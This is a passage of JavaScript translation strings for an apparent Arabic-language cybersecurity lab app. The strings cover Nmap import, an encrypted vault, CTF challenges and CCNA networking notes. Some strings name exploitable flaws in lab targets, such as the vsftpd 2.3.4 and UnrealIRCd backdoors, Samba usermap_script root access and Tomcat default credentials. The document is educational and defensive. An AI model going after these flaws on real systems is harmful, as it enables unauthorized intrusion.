  Object.assign(I18N_EN, {"نزّل التقرير Markdown": "Download Markdown report", "انسخ التقرير": "Copy report", "احفظه في الخزنة المشفرة": "Save to encrypted vault", "اسم الماشين *": "Machine name *", "الـIP": "IP address", "خلصتها ✓": "Completed ✓", "الخدمات المفتوحة": "Open services", "+ خدمة": "+ Service", "أو استورد نتيجة Nmap من قسم الفحص وهي هتملى الخدمات لوحدها.": "Or import an Nmap result from the Scan section and services fill in automatically.", "ملاحظات": "Notes", "احفظ": "Save", "مثال: Metasploitable 2": "Example: Metasploitable 2", "تقرير لاب": "Lab report", "الهدف (IP)": "Target (IP)", "نظام التشغيل": "Operating system", "المستوى": "Level", "إعداد": "Prepared by", "التاريخ": "Date", "التقدم": "Progress", "خطوة": "steps", "تقرير تعليمي على ماشين لاب مصرح بيها (جهازي / لاب الكلية).": "Educational report on an authorized lab machine (my device / college lab).", "خطوات الهجوم": "Attack steps", "النتيجة المتوقعة": "Expected result", "ملحوظة": "Note", "الخدمات": "Services", "تقرير": "Report", "إبراهيم": "Ibrahim"});
  Object.assign(I18N_EN, {"💥 أشهر الهجمات": "💥 Famous Attacks", "🏁 تحديات CTF": "🏁 CTF Challenges", "🛡️ كشف الهجمات والتعامل معاها": "🛡️ Detect & Respond to Attacks", "تاريخ + تطبيق في اللاب": "History + lab practice", "تحديات وأعلام": "Challenges & flags", "دفاع واستجابة": "Defense & response", "مرجع شامل": "Complete reference", "كل أوامر Linux اللي ممكن تحتاجها، متقسمة أقسام. لو أول مرة، ابدأ بدليل المبتدئين فوق وجرّب كل أمر بإيدك.": "Every Linux command you might need, organized in sections. If this is your first time, start with the beginner guide above and try each command yourself.", "أشهر الهجمات اللي حصلت فعلًا: القصة، الأوامر عشان تطبق التقنية على ماشين اللاب بتاعتك بس، والدفاع. الـIP اللي في الأوامر هو ماشين اللاب، عدّله لو ماشينك عنوانها مختلف.": "The most famous real attacks: the story, the commands to practice the technique on your lab machine only, and the defense. The IP in the commands is the lab machine; change it if yours differs.", "حل التحديات واكسب نقاط. كل تحدية ليها علم (flag) وتلميح لو وقفت. تقدمك بيتحفظ هنا.": "Solve challenges and earn points. Each challenge has a flag and a hint if you get stuck. Your progress is saved here.", "إزاي تكتشف الهجمات على جهازك أو سيرفرك وتتعامل معاها: علامات الاختراق، قراءة اللوجز، الجدار الناري، والاستجابة للحوادث خطوة بخطوة.": "How to detect attacks on your device or server and handle them: signs of compromise, reading logs, the firewall, and incident response step by step.", "ماشين اللاب الأساسية بتاعة السكاشن.": "The main lab machine from the course sections.", "اتعملت من نتيجة فحص NetScope.": "Created from a NetScope scan result."});
  Object.assign(I18N_EN, {"الدفاع والوقاية": "Defense and prevention", "حدّث الخدمات القديمة واقفل أي بورت مش محتاجه.": "Update old services and close any port you do not need.", "استخدم كلمات مرور قوية وعطّل الدخول الافتراضي والمجهول.": "Use strong passwords and disable default and anonymous logins.", "شغّل الخدمات المشفرة بس (SSH/HTTPS بدل Telnet/FTP/HTTP).": "Run encrypted services only (SSH/HTTPS instead of Telnet/FTP/HTTP).", "راجع صلاحيات المشاركات وقواعد البيانات وما تعرضهاش على الشبكة.": "Review share and database permissions and do not expose them to the network."});
  Object.assign(I18N_EN, {"استخدم كلمات مرور قوية وعطّل الدخول الافتراضي وAnonymous.": "Use strong passwords and disable default and anonymous logins."});
  Object.assign(I18N_EN, {"اللاب والفحص والخزنة في نظرة واحدة": "Lab, scanning and vault at a glance", "+ ماشين": "+ Machine", "أهلًا": "Welcome", "اللاب والفحص والخزنة المشفرة في برنامج واحد.": "Lab, scanning and the encrypted vault in one app.", "اشتغل بس على ماشينز وشبكات بتاعتك أو مصرح لك تختبرها.": "Only work on machines and networks you own or are authorized to test.", "خطواتك": "your steps", "خلصتها": "completed", "من خطواتك": "of your steps", "ملاحظة": "notes", "لسه ما اتعملتش": "not created yet", "مفتوحة دلوقت": "open now", "مقفولة وآمنة": "locked and safe", "أوامر جاهزة": "Ready commands", "في مكتبة الأوامر": "in the commands library", "ماشينزك بترتيبك": "Latest machines you worked on", "لسه مفيش ماشينز.": "No machines yet.", "ضيف أول ماشين": "Add your first machine", "من غير IP": "No IP", "خدمة": "services", "مخاطر": "Risk", "خطوات": "Steps", "افتح الماشين": "Open machine", "التقرير": "Report", "تقدم خطوات الهجوم": "Attack steps progress", "ماشين جديدة": "New machine", "افحص شبكة": "Scan a network"});
  Object.assign(I18N_EN, {"الماشينز وخطوات الهجوم والتقارير": "Machines, attack steps and reports", "تحليل فحص Nmap وربط اللاب": "Nmap scan analysis and laptop link", "أوامر جاهزة للنسخ": "Ready-to-copy commands", "ملاحظاتك مشفرة بـAES-256": "Your notes encrypted with AES-256", "البروفايل والمظهر والبيانات": "Profile, appearance and data", "البرنامج ده اتعمل وبيتطوّر مع رفاعي. كلّمه في الشات وقولّه يضيف أو يعدّل، والتحديث هيوصلك هنا لوحده من غير ما تثبّت حاجة من جديد.": "This app was built and is developed with Refaey. Talk to him in chat and tell him what to add or change; the update will arrive here automatically with nothing to reinstall.", "نسخة الواجهة الحالية:": "Current interface version:", "شيّك على تحديثات رفاعي": "Check for Refaey updates", "اختار لغة الواجهة. محتوى الماشينز التعليمي بالعربي.": "Choose the app language. Everything switches with it.", "من غير اسم": "No name", "الاسم (بيظهر في التقارير)": "Name (shown in reports)", "الـTitle": "Title", "الـBio": "Bio", "احفظ البروفايل": "Save profile", "الألوان والجرافيك": "Colors and graphics", "اختار ثيم سايبر على ذوقك، والجرافيك يدوي Low / Balanced / High بس — مفيش Auto. نفس المشهد في كل مستوى، وعلى Low أهدى وأخف عشان الفون ما يسخنش.": "Pick a cyber theme. Graphics are manual Low / Balanced / High only, no Auto. Same scene at every level; Low is calmer and lighter so the phone stays cool.", "أخف وأهدى": "Lighter and calmer", "حركة كاملة": "Full motion", "بياناتك على الفون ده": "Your data on this phone", "الماشينز وخطواتك محفوظة محليًا، وملاحظات الخزنة مشفرة. صدّر نسخة JSON قبل ما تغيّر فون.": "Machines and steps are stored locally, and vault notes are encrypted. The backup contains progress only, with no vault or secrets.", "تصدير نسخة احتياطية JSON": "Export progress JSON", "استيراد نسخة JSON": "Import and merge progress", "Reset كل البيانات": "Reset all data", "عن CyberLab": "About CyberLab", "لاب + فحص شبكة + خزنة مشفرة في برنامج واحد، بيشتغل أوفلاين. الفحص هنا بيحلّل نتيجة Nmap اللي تطلعها من اللاب، والفحص المباشر من اللاب هييجي في مرحلة جاية. استخدمه بس على أجهزة وشبكات بتاعتك أو مصرح لك تختبرها.": "Lab + network scanning + encrypted vault in one app that works offline. Scanning here analyzes the Nmap result from your laptop, and direct laptop scanning is built in. Only use it on devices and networks you own or are authorized to test.", "خدمة مفتوحة": "open services", "حوّله لماشين في اللاب بخطوات هجوم جاهزة": "Convert to a lab machine with ready attack steps", "فحص الشبكة يدوي (NetScope)": "Manual network scan (NetScope)", "على اللاب شغّل Nmap على شبكتك أو ماشين اللاب بتاعتك وطلّع النتيجة XML، وبعدين الصقها أو ارفعها هنا. البرنامج هيحلّل الخدمات والمخاطر ويحوّل كل جهاز لماشين بخطوات جاهزة.": "On your laptop, run Nmap against your network or lab machine and export XML, then paste or upload it here. The app analyzes services and risks and turns each host into a machine with ready steps.", "نتيجة الفحص XML": "Scan result XML", "الصق محتوى scan.xml هنا…": "Paste scan.xml content here…", "حلّل النتيجة": "Analyze result", "ارفع ملف scan.xml": "Upload scan.xml file", "جرّب بنتيجة جاهزة (Metasploitable)": "Try a sample result (Metasploitable)", "افحص بس أجهزة وشبكات بتاعتك أو مصرح لك رسميًا تختبرها.": "Only scan devices and networks you own or are officially authorized to test.", "🔗 ربط اللاب (مباشرة على الواي فاي)": "🔗 Laptop link (direct over Wi-Fi)", "شغّل أداة": "Run the", "على اللاب (نفس الواي فاي بتاع الفون)، وحط عنوان اللاب وكود الربط اللي هيظهروا عندك، وبعدين افحص من هنا على طول والنتيجة هتتحلّل لوحدها.": "tool on your laptop (same Wi-Fi as the phone), enter the laptop address and link code shown there, then scan from here and the result is analyzed automatically.", "عنوان اللاب": "Laptop address", "كود الربط": "Link code", "الهدف (IP أو شبكة اللاب بتاعتك)": "Target (your lab IP or network)", "نوع الفحص": "Scan type", "سريع — أهم 100 بورت + الخدمات": "Quick — top 100 ports + services", "كامل — خدمات + نظام التشغيل": "Full — services + OS detection", "اكتشاف أجهزة بس": "Host discovery only", "⏳ اللاب بيفحص دلوقت…": "⏳ Laptop is scanning…", "افحص من اللاب دلوقت": "Scan from laptop now", "اختبر الاتصال باللاب": "Test laptop connection", "هات آخر فحص من اللاب": "Fetch last laptop scan", "الربط على الشبكة المحلية بس وبكود، وافحص بس أجهزة وشبكات بتاعتك أو مصرح لك رسميًا تختبرها.": "The link is local-network only with a code. Only scan devices and networks you own or are officially authorized to test.", "اعمل خزنتك المشفرة": "Create your encrypted vault", "ملاحظاتك وتقاريرك هتتشفر بـAES-256 وكلمة مرورك بس هي اللي تفتحها. كلمة المرور مش بتتخزن في أي حتة، فلو نسيتها البيانات مش هترجع.": "Your notes and reports are encrypted with AES-256 and only your password opens them. The password is stored nowhere, so if you forget it the data cannot be recovered.", "كلمة مرور الخزنة": "Vault password", "8 حروف على الأقل": "At least 8 characters", "كررها": "Repeat it", "اعمل الخزنة": "Create vault", "الخزنة مقفولة": "Vault is locked", "فيها": "It contains", "ملاحظة مشفرة.": "encrypted notes.", "كلمة المرور": "Password", "افتح الخزنة": "Open vault", "صدّر نسخة مشفرة احتياطية": "Export encrypted backup", "🔓 الخزنة مفتوحة": "🔓 Vault is open", "هتتقفل لوحدها بعد 3 دقايق أو لو خرجت من التطبيق.": "It locks automatically after 3 minutes or when you leave the app.", "+ ملاحظة سرية": "+ Secret note", "نسخة مشفرة": "Encrypted backup", "اقفل دلوقت": "Lock now", "نسخ": "Copy", "الخزنة فاضية. ضيف أول ملاحظة سرية، أو احفظ تقرير ماشين جواها.": "The vault is empty. Add your first secret note, or save a machine report in it.", "الخزنة اتفتحت": "Vault opened", "الخزنة اتقفلت": "Vault locked", "من غير ماشين (TARGET_IP)": "No machine (TARGET_IP)", "ابحث عن أمر أو أداة…": "Search for a command or tool…", "بحث في الأوامر": "Search commands", "حط IP ماشين في الأوامر": "Put a machine IP in commands", "مفيش أوامر مطابقة.": "No matching commands.", "ابحث باسم الماشين أو الـIP…": "Search by machine name or IP…", "بحث في الماشينز": "Search machines", "+ ماشين جديدة": "+ New machine", "مفيش ماشينز مطابقة هنا.": "No matching machines here.", "لسه مفيش خدمات. استورد نتيجة فحص من قسم الفحص أو عدّل الماشين وضيفها يدويًا.": "No services yet. Import a scan result from the Scan section or edit the machine and add them manually.", "إكمال خطوة": "Complete step", "النتيجة المتوقعة:": "Expected result:", "ملاحظتي:": "My note:", "ملاحظة": "Note", "حذف الخطوة": "Delete step", "→ كل الماشينز": "→ All machines", "خلصت": "Completed", "من": "of", "خطوة": "steps", "طلّع التقرير": "Generate report", "ولّد خطوات من الخدمات": "Generate steps from services", "الخدمات والمخاطر": "Services and risks", "ابحث في الأوامر والخطوات…": "Search commands and steps…", "بحث في الخطوات": "Search steps", "لسه مفيش خطوات.": "No steps yet.", "+ خطوة من عندي": "+ Add my own step", "نقطة": "points", "العلم": "Flag", "سلّم العلم": "Submit flag", "📘 دليل المبتدئين": "📘 Beginner guide", "أول مرة تستخدم Linux؟ الدليل ده بيعرّفك على التيرمينال والأوامر من الصفر قبل ما تبدأ الأقسام.": "First time using Linux? This guide introduces the terminal and commands from zero before you start the sections.", "اقفل الدليل": "Close guide", "افتح الدليل وابدأ": "Open the guide and start", "🏁 نقاطك:": "🏁 Your score:", "حليت": "Solved", "تحدية": "challenges"});
  Object.assign(I18N_EN, {"استورد نتيجة Nmap وحلّل المخاطر": "Import an Nmap result and analyze risks", "مكتبة أوامر جاهزة للنسخ": "Ready-to-copy commands library", "ملاحظات وتقارير مشفرة بكلمة مرورك": "Notes and reports encrypted with your password", "البروفايل والبيانات": "Profile and data", "الماشين": "Machine", "الخدمات وخطوات الهجوم والتقرير": "Services, attack steps and report"});
  Object.assign(I18N_EN, {"DistCC بيقبل أوامر تنفيذ عن بعد من غير تحقق كفاية": "DistCC accepts remote command execution without enough authentication", "FTP من غير تشفير، وغالبًا بيقبل دخول Anonymous أو باسوردات ضعيفة": "FTP is unencrypted and often allows anonymous login or weak passwords", "HTTP من غير تشفير، شوف إصدار السيرفر والصفحات المتاحة": "HTTP is unencrypted; check the server version and available pages", "MySQL مكشوف على الشبكة، وغالبًا root من غير باسورد أو بباسورد ضعيف": "MySQL is exposed to the network, often with root having no or a weak password", "PostgreSQL مكشوف على الشبكة وبياناته الافتراضية ضعيفة": "PostgreSQL is exposed to the network with weak default credentials", "SMB مفتوح: مشاركات ملفات ومعلومات عن الجهاز، ولازم يتقفل من بره الشبكة": "SMB is open: file shares and host information; it must be blocked from outside the network", "SSH آمن نسبيًا، الخطر بس لو الباسوردات ضعيفة وقابلة للتخمين": "SSH is relatively safe; the risk is weak, guessable passwords", "Samba 3.0.x مصابة بثغرة usermap_script اللي بتدي root": "Samba 3.0.x is vulnerable to usermap_script, which gives root", "Telnet بيبعت كل حاجة من غير تشفير، بما فيها الباسوردات": "Telnet sends everything unencrypted, including passwords", "Tomcat Manager ببيانات افتراضية ممكن يرفع ملفات وينفذ كود": "Tomcat Manager with default credentials can upload files and execute code", "UnrealIRCd المصابة فيها باب خلفي معروف": "Vulnerable UnrealIRCd contains a known backdoor", "VNC بيدي تحكم كامل في الشاشة، وباسورده غالبًا ضعيف": "VNC gives full screen control and its password is often weak", "vsftpd 2.3.4 فيها باب خلفي معروف بيدي root على طول": "vsftpd 2.3.4 contains a known backdoor that gives root immediately", "خدمة مفتوحة، راجع إصدارها وإعداداتها": "Open service; review its version and configuration", "## الخدمات المكتشفة": "## Discovered services", "| البورت | الخدمة | الإصدار | الخطورة | السبب |": "| Port | Service | Version | Risk | Reason |", "تقدم خطوات الهجوم": "Attack steps progress", "إ": "I"});
  Object.assign(I18N_EN, {"🧰 أدوات سريعة": "🧰 Quick Tools", "أدوات يومية": "Everyday tools", "أدوات هتحتاجها وانت شغال: ترميز وفك ترميز، تعريف نوع الهاش، قوة كلمة المرور وتوليد كلمات مرور قوية. كلها بتشتغل على جهازك بس.": "Tools you will need while working: encode/decode, hash identification, password strength and strong password generation. All run on your device only.", "🔤 ترميز وفك ترميز": "🔤 Encode / Decode", "اكتب النص واختار العملية، والنتيجة هتظهر تحت.": "Type the text, pick an operation, and the result appears below.", "اكتب النص هنا...": "Type text here...", "Base64 ترميز": "Base64 encode", "Base64 فك": "Base64 decode", "Hex ترميز": "Hex encode", "Hex فك": "Hex decode", "URL ترميز": "URL encode", "URL فك": "URL decode", "عكس النص": "Reverse text", "Binary ترميز": "Binary encode", "Binary فك": "Binary decode", "SHA-256 هاش": "SHA-256 hash", "النتيجة هتظهر هنا": "Result appears here", "نسخ النتيجة": "Copy result", "🔎 تعريف نوع الهاش": "🔎 Hash identifier", "الصق الهاش وهنقولك نوعه المحتمل من شكله وطوله.": "Paste a hash and we will tell you its likely type from its shape and length.", "الصق الهاش هنا...": "Paste hash here...", "عرّف الهاش": "Identify hash", "💪 قوة كلمة المرور": "💪 Password strength", "جرّب قوة أي كلمة مرور. الفحص بيحصل على جهازك بس ومفيش حاجة بتتبعت.": "Test any password strength. The check happens on your device only; nothing is sent.", "اكتب كلمة المرور...": "Type the password...", "قيّم القوة": "Check strength", "🎲 توليد كلمة مرور قوية": "🎲 Generate a strong password", "الطول:": "Length:", "ولّد كلمة مرور": "Generate password", "كلمة المرور هتظهر هنا": "Password appears here", "نسخ كلمة المرور": "Copy password", "احفظها في الخزنة المشفرة على طول عشان ما تضيعش.": "Save it in the encrypted vault right away so you do not lose it.", "النص ده مش صالح للعملية دي، اتأكد من صيغته": "This text is not valid for that operation; check its format", "اتنسخت النتيجة": "Result copied", "اتنسخت كلمة المرور": "Password copied", "الصق هاش الأول.": "Paste a hash first.", "ده bcrypt — هاش كلمات مرور قوي وبطيء، كسره صعب جدًا.": "This is bcrypt — a strong, slow password hash; very hard to crack.", "ده SHA-512 crypt — بتاع كلمات مرور لينكس (/etc/shadow).": "This is SHA-512 crypt — Linux password hashing (/etc/shadow).", "ده MD5 crypt — قديم وضعيف.": "This is MD5 crypt — old and weak.", "طوله": "Length", "حرف هيكس: غالبًا": "hex chars: likely", "MD5 (أو NTLM) — ضعيف وسريع الكسر.": "MD5 (or NTLM) — weak and fast to crack.", "SHA-1 — قديم ومكسور عمليًا.": "SHA-1 — old and practically broken.", "SHA-256 — قوي وشائع.": "SHA-256 — strong and common.", "SHA-512 — قوي جدًا.": "SHA-512 — very strong.", "هيكس طوله": "Hex length", "حرف — مش طول هاش قياسي مشهور.": "chars — not a standard hash length.", "شكله مش هاش هيكس قياسي. ممكن يكون Base64 أو هاش بصيغة خاصة.": "Not a standard hex hash shape. It may be Base64 or a special format.", "اكتب كلمة مرور الأول.": "Type a password first.", "ضعيفة جدًا — تتكسر بسرعة. طوّلها وخلط حروف وأرقام ورموز.": "Very weak — cracks quickly. Make it longer and mix letters, numbers and symbols.", "متوسطة — تنفع لحسابات عادية، بس طوّلها للحسابات المهمة.": "Medium — fine for ordinary accounts, but lengthen it for important ones.", "قوية — صعب تتكسر بالتخمين.": "Strong — hard to guess.", "قوية جدًا — ممتازة.": "Very strong — excellent.", "حوالي": "about", "بت إنتروبيا": "bits of entropy"});
  Object.assign(I18N_EN, {"ACL موسعة": "Extended ACL", "ACL يعني إيه": "What is an ACL", "C يعني متصل مباشرة، S ثابت، O يعني OSPF": "C means directly connected, S static, O means OSPF", "DHCP بيوزع العناوين": "DHCP assigns addresses", "DNS بيترجم الأسماء": "DNS translates names", "FTP 21، SSH 22، Telnet 23، DNS 53، HTTP 80، HTTPS 443، SMB 445، RDP 3389. دي نفس البورتات اللي بتشوفها في فحص Nmap.": "FTP 21, SSH 22, Telnet 23, DNS 53, HTTP 80, HTTPS 443, SMB 445, RDP 3389. These are the same ports you see in an Nmap scan.", "NAT بيعمل إيه": "What NAT does", "OSPF باختصار": "OSPF in brief", "Physical (كابلات وإشارات) ← Data Link (MAC وSwitch) ← Network (IP وRouter) ← Transport (TCP/UDP وبورتات) ← Session ← Presentation ← Application (HTTP وDNS). احفظها: Please Do Not Throw Sausage Pizza Away.": "Physical (cables and signals) ← Data Link (MAC and Switch) ← Network (IP and Router) ← Transport (TCP/UDP and ports) ← Session ← Presentation ← Application (HTTP and DNS). Remember it: Please Do Not Throw Sausage Pizza Away.", "SSH بدل Telnet": "SSH instead of Telnet", "SSID مخفي مش أمان": "A hidden SSID is not security", "STP بيمنع اللوب": "STP prevents loops", "TCP بيبدأ بـSYN ثم SYN-ACK ثم ACK. فهمها أساس كشف هجمات SYN Flood والفحص بـNmap.": "TCP starts with SYN, then SYN-ACK, then ACK. Understanding it is the basis for detecting SYN Flood attacks and Nmap scanning.", "TCP مقابل UDP": "TCP vs UDP", "TCP موثوق وبيأكد الاستلام ويرتب البيانات (ويب وإيميل). UDP سريع من غير تأكيد (فيديو وDNS وألعاب).": "TCP is reliable, confirms delivery and orders data (web and email). UDP is fast with no confirmation (video, DNS and games).", "Trunk بين سويتشين": "Trunk between two switches", "User EXEC (>) ثم Privileged (#) بأمر enable، ثم Global Config بـconfigure terminal، ثم وضع الإنترفيس.": "User EXEC (>) then Privileged (#) with the enable command, then Global Config with configure terminal, then interface mode.", "VLANs بتفصل الأقسام والسيرفرات عن المستخدمين، فاختراق قسم ما يوصلش للباقي.": "VLANs separate departments and servers from users, so compromising one department does not reach the rest.", "WPA2 وWPA3": "WPA2 and WPA3", "WPA3 الأحدث والأقوى. WEP مكسور من زمان وWPS ثغرة معروفة — اقفلهم.": "WPA3 is the newest and strongest. WEP has been broken for ages and WPS is a known vulnerability — disable them.", "أساسيات الشبكات من CCNA متقسمة أقسام: OSI وعناوين IP وSubnetting بأمثلة محلولة، سويتشينج وVLAN، راوتنج، NAT وDHCP، ACL، أوامر سيسكو، وايرلس، تشخيص أعطال وأمان شبكة.": "CCNA networking fundamentals organized in sections: OSI, IP addressing and subnetting with worked examples, switching and VLANs, routing, NAT and DHCP, ACLs, Cisco commands, wireless, troubleshooting and network security.", "أشهر البورتات": "Most famous ports", "أمان البورت": "Port security", "أوضاع الإعداد": "Configuration modes", "أول 24 بت للشبكة و8 للأجهزة: 256 عنوان، 254 جهاز صالح بعد حذف عنوان الشبكة والبرودكاست.": "First 24 bits for the network and 8 for hosts: 256 addresses, 254 usable hosts after removing the network and broadcast addresses.", "أول خطوة في أي جهاز شبكة. كلمات المصنع معروفة ومنشورة، وبيها اتعمل جيش Mirai.": "The first step on any network device. Factory passwords are known and published, and they were used to build the Mirai army.", "أول عنوان في الشبكة هو عنوانها وما يتعينش لجهاز، وآخر عنوان برودكاست بيكلم كل الأجهزة.": "The first address in a network is its network address and is never assigned to a host; the last is the broadcast address that talks to all hosts.", "أي وجهة مش معروفة تروح للراوتر ده — ده باب النت": "Any unknown destination goes to this router — that is the door to the internet", "إخفاء اسم الشبكة ما بيحميهاش، الأدوات بتشوفها عادي. الحماية الحقيقية كلمة مرور قوية وتشفير حديث.": "Hiding the network name does not protect it; tools see it anyway. Real protection is a strong password and modern encryption.", "إنشاء VLAN": "Create a VLAN", "ابدأ من تحت: كابل وبورت شغالين؟ بعدين IP صح؟ بعدين البوابة؟ بعدين DNS؟ ما تقفزش لآخر طبقة.": "Start from the bottom: cable and port working? Then correct IP? Then the gateway? Then DNS? Do not jump to the top layer.", "اختبر البوابة": "Test the gateway", "اختبر النت برقم": "Test the internet by number", "اختبر نفسك الأول": "Test yourself first", "اعزل الضيوف عن شبكتك الأساسية بـVLAN أو SSID منفصل عشان ما يوصلوا لأجهزتك.": "Isolate guests from your main network with a VLAN or separate SSID so they cannot reach your devices.", "اقفل الخدمات الزيادة": "Disable extra services", "الإعدادات الشغالة دلوقت": "Currently running configuration", "الجهاز بيطلب بـDiscover، الخادم يعرض Offer، الجهاز يطلب Request، الخادم يؤكد ACK. احفظها DORA.": "The device requests with Discover, the server offers Offer, the device requests Request, the server confirms ACK. Remember it as DORA.", "الخاص جوه شبكتك: 10.0.0.0/8 و172.16.0.0/12 و192.168.0.0/16. العام على النت وبيتوزع من مزود الخدمة.": "Private inside your network: 10.0.0.0/8, 172.16.0.0/12 and 192.168.0.0/16. Public on the internet and assigned by the service provider.", "الراوتر بيقرر إزاي": "How the router decides", "السويتش بيشتغل إزاي": "How the switch works", "العنوان الخاص والعام": "Private vs public addresses", "الـ/26 يعني بلوك 64: الشبكات 0 و64 و128 و192. كل شبكة 62 جهاز. الشبكة الأولى: من 192.168.1.1 لحد 192.168.1.62 والبرودكاست .63.": "A /26 means a block of 64: networks 0, 64, 128 and 192. Each network has 62 hosts. The first network: from 192.168.1.1 to 192.168.1.62, broadcast .63.", "القاعدة الذهبية": "The golden rule", "المصافحة الثلاثية": "The three-way handshake", "بتمنع Telnet من أي حد لأي حد — مثال عملي للأمان": "Blocks Telnet from anyone to anyone — a practical security example", "بيبص على IP الوجهة ويدور في جدول الراوتنج على أطول تطابق (Longest Prefix Match) ويبعت للخطوة الجاية.": "It looks at the destination IP, searches the routing table for the longest match (Longest Prefix Match) and forwards to the next hop.", "بيترجم عناوين خاصة كتير لعنوان عام واحد عشان كل البيت يطلع نت من IP واحد. عشان كده عنوانك بره غير عنوانك جوه.": "It translates many private addresses to one public address so the whole house reaches the internet from one IP. That is why your outside address differs from your inside one.", "بيتعلم عناوين MAC من الترافيك وبيبني جدول، وبعدين يبعت الفريم للبورت الصح بس بدل ما يغرّق الكل.": "It learns MAC addresses from traffic and builds a table, then sends the frame only to the right port instead of flooding everyone.", "بيحدد عدد عناوين MAC المسموحة على البورت وبيقفل لو حد غريب وصل": "Limits the number of MAC addresses allowed on the port and shuts it if a stranger connects", "بيشيل ترافيك كل الـVLANs وبيعلمها بـ802.1Q": "Carries traffic for all VLANs and tags it with 802.1Q", "بيوريك الترافيك بيقف فين بالظبط (traceroute في لينكس)": "Shows you exactly where traffic stops (traceroute on Linux)", "تتبع المسار": "Trace the path", "تحديث الفيرموير": "Update the firmware", "تسمية الجهاز": "Name the device", "تطبيق ACL على إنترفيس": "Apply an ACL to an interface", "تعيين IP لإنترفيس": "Assign an IP to an interface", "تعيين بورت لـVLAN": "Assign a port to a VLAN", "تقسيم الشبكة": "Subnetting the network", "ثغرات الراوترات والسويتشات بتتصلح بالتحديثات. جهاز قديم من غير تحديث هدف سهل.": "Router and switch vulnerabilities are fixed by updates. An old device without updates is an easy target.", "جدول ARP": "ARP table", "حالة الإنترفيسات": "Interface status", "حجز عنوان ثابت": "Reserve a static address", "حساب عدد الأجهزة": "Calculate the number of hosts", "حفظ الإعدادات": "Save the configuration", "راوت ثابت": "Static route", "شبكات وأساسيات": "Networking and fundamentals", "شبكة الوجهة ثم القناع ثم الخطوة الجاية": "Destination network, then mask, then next hop", "شبكة ضيوف": "Guest network", "طبقات OSI السبعة": "The seven OSI layers", "عدد الأجهزة = 2 أس (32 ناقص البريفكس) ناقص 2. مثال /27: 2 أس 5 ناقص 2 = 30 جهاز.": "Number of hosts = 2 to the power of (32 minus the prefix) minus 2. Example /27: 2^5 minus 2 = 30 hosts.", "عرض الإعدادات": "Show the configuration", "عرض جدول MAC": "Show the MAC table", "عرض جدول الراوتنج": "Show the routing table", "عشان لو الجهاز وقع ترجع إعداداته في دقايق": "So if the device dies you can restore its configuration in minutes", "على سويتش سيسكو": "On a Cisco switch", "على ويندوز: العنوان والقناع والبوابة وDNS في نظرة واحدة": "On Windows: address, mask, gateway and DNS at a glance", "عنوان الشبكة والبرودكاست": "Network and broadcast addresses", "غيّر كلمات المرور الافتراضية": "Change default passwords", "فحص إعدادات جهازك": "Check your device settings", "في 2.4GHz القنوات اللي ما بتتداخلش: 1 و6 و11. اختيار قناة زحمة بيبطأ الشبكة.": "On 2.4GHz the non-overlapping channels are 1, 6 and 11. Choosing a crowded channel slows the network.", "في آخر كل ACL في منع ضمني لكل حاجة. لو نسيت permit any هتقفل الشبكة كلها.": "At the end of every ACL there is an implicit deny for everything. If you forget permit any you will block the whole network.", "قائمة قواعد على الراوتر بتسمح أو تمنع ترافيك حسب المصدر والوجهة والبورت. أول قاعدة تطابق بتتنفذ.": "A list of rules on the router that permits or denies traffic based on source, destination and port. The first matching rule is applied.", "قنوات الواي فاي": "Wi-Fi channels", "كل إنترفيس وعنوانه وحالته في جدول واحد": "Every interface with its address and status in one table", "كل بورت مفتوح باب محتمل. اقفل Telnet وHTTP للإدارة واستخدم SSH وHTTPS.": "Every open port is a potential door. Disable Telnet and HTTP for management and use SSH and HTTPS.", "كلمة مرور للكونسول": "Console password", "لما نفس الشبكة تيجي من مصدرين، الأقل مسافة إدارية يكسب: متصل 0، ثابت 1، OSPF 110.": "When the same network comes from two sources, the lowest administrative distance wins: connected 0, static 1, OSPF 110.", "لو البوابة ما ردتش المشكلة محلية: كابل أو سويتش أو إعداد IP": "If the gateway does not reply, the problem is local: cable, switch or IP settings", "لو جهاز خد 169.254.x.x يبقى ما وصلش لخادم DHCP. علامة تشخيص مهمة.": "If a device gets 169.254.x.x it never reached a DHCP server. An important diagnostic sign.", "لو ده فشل المشكلة في الجهاز نفسه": "If this fails, the problem is in the device itself", "لو رد والمواقع ما فتحتش، المشكلة DNS مش اتصال": "If it replies but websites do not open, the problem is DNS, not connectivity", "لو سيرفر أو طابعة، احجز له عنوان في DHCP أو عيّنه ثابت بره نطاق التوزيع عشان ما يحصلش تعارض.": "For a server or printer, reserve an address in DHCP or assign it statically outside the pool to avoid conflicts.", "لو في مسارين بين سويتشين من غير STP، البرودكاست هيلف للأبد ويوقع الشبكة. STP بيقفل مسار احتياطي ويفتحه عند الحاجة.": "If there are two paths between switches without STP, broadcasts loop forever and bring the network down. STP blocks a backup path and opens it when needed.", "مثال محلول: 192.168.1.0/26": "Worked example: 192.168.1.0/26", "مسافة إدارية": "Administrative distance", "معنى /24": "What /24 means", "من غير DNS هتكتب IPs بدل أسماء المواقع. هجمات تسميم DNS بتحولك لمواقع مزيفة.": "Without DNS you would type IPs instead of website names. DNS poisoning attacks redirect you to fake sites.", "من غير الحفظ ده، أي إعادة تشغيل بتمسح شغلك": "Without this save, any reboot wipes your work", "من وضع الإعدادات العامة": "From global configuration mode", "منع شبكة من الوصول": "Block a network from access", "منهجية الطبقات": "Layered methodology", "مين على شبكتك المحلية وعناوين MAC بتاعتهم": "Who is on your local network and their MAC addresses", "نسخ احتياطي للإعدادات": "Back up the configuration", "وبعدين access-list 10 permit any عشان الباقي يعدي": "Then access-list 10 permit any so the rest passes", "وبعدين crypto key generate rsa — إدارة مشفرة بدل نص صريح": "Then crypto key generate rsa — encrypted management instead of plaintext", "وبعدين ip access-group 10 in": "Then ip access-group 10 in", "وبعدين name Sales — من وضع الإعدادات العامة": "Then name Sales — from global configuration mode", "وبعدين network 192.168.1.0 0.0.0.255 area 0 — بروتوكول بيحسب أقصر مسار وبيتحدث تلقائيًا": "Then network 192.168.1.0 0.0.0.255 area 0 — a protocol that computes the shortest path and updates automatically", "وبعدين no shutdown عشان يشتغل": "Then no shutdown to bring it up", "وبعدين password كلمة-سر ثم login": "Then password <secret> then login", "وبعدين switchport mode access ثم switchport access vlan 10": "Then switchport mode access then switchport access vlan 10", "⌨️ أوامر سيسكو IOS": "⌨️ Cisco IOS commands", "🌍 NAT وDHCP وDNS": "🌍 NAT, DHCP and DNS", "🌐 شبكات CCNA": "🌐 CCNA Networking", "📘 نموذج OSI وTCP/IP": "📘 OSI and TCP/IP models", "📶 الوايرلس": "📶 Wireless", "🔀 السويتشينج وVLAN": "🔀 Switching and VLANs", "🔐 أمان الشبكة 